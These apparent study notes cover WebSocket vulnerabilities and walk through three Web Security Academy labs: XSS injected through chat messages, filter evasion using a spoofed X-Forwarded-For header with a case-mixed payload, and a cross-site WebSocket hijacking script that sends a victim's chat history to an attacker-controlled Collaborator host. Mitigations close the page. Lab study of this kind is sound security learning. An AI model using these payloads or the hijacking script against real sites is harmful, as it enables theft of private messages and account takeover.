[Home](../README.md) / [All topics](README.md) / Browser attacks

# WebSocket vulnerabilities

| At a glance | |
|---|---|
| **What it means** | Problems in live, two-way connections such as chat. |
| **What can go wrong** | Private messages are read, or harmful messages reach other users. |
| **Best fix** | Protect the handshake against CSRF, and check every message on the server. |
| **Practice** | 3 labs, step by step |

**Go to:** [What it is](#what-it-is) · [Impact](#impact) · [Labs](#labs) · [Mitigation](#mitigation)

## What it is

A WebSocket keeps a connection open so the browser and server can send messages at any time. It is used for chat and streaming. Burp shows the messages under **Proxy > WebSockets history**.

## Impact

- Normal web flaws, such as XSS and SQL injection, through messages.
- Another site opens the connection as the victim and reads private messages.
- Actions are sent in the victim's name.

## Labs

Select a lab to open its steps.

<details>
<summary><b>Lab 1: Change a message</b></summary>

**Goal:** Show an alert in the support agent's browser.

**Method:** The browser encodes your text before sending, but the server doesn't check it. Change it on the way.

**Steps**

1. Send a chat message and find it in **WebSockets history**.
2. Send another with `<`. The browser encodes it.
3. Turn on intercept, send a message and replace the text with:

```html
<img src=1 onerror='alert(1)'>
```

</details>

<details>
<summary><b>Lab 2: Change the handshake</b></summary>

**Goal:** Show an alert although the site blocks you.

**Method:** The block uses your IP address, and a header can fake it. Then disguise the payload.

**Steps**

1. Send the first lab's payload from Repeater. It is blocked, and so is your address.
2. Click **Reconnect** and add this header to the handshake:

```http
X-Forwarded-For: 1.1.1.1
```

3. Use mixed letters and backticks to pass the filter:

```html
<img src=1 oNeRrOr=alert`1`>
```

</details>

<details>
<summary><b>Lab 3: Cross-site WebSocket hijacking</b></summary>

**Goal:** Read the victim's chat and log in as them.

**Method:** The handshake relies only on cookies, so your page can open the connection as the victim.

**Steps**

1. Open the chat and reload the page. `READY` makes the server send all earlier messages.
2. Check the handshake. It has no CSRF token.
3. Put this on the exploit server and deliver it:

```html
<script>
var ws = new WebSocket('wss://YOUR-LAB-ID.web-security-academy.net/chat');
ws.onopen = function() {
  ws.send("READY");
};
ws.onmessage = function(event) {
  fetch('https://YOUR-COLLABORATOR', {method: 'POST', mode: 'no-cors', body: event.data});
};
</script>
```

4. Poll **Collaborator**, find the password in the chat and log in.

</details>

## Mitigation

- Use `wss://` (encrypted), not `ws://`.
- Protect the handshake against CSRF.
- Validate data on both the server and the client.

---

Previous: [Prototype pollution](26-prototype-pollution.md) | Next: [Directory traversal](28-directory-traversal.md)
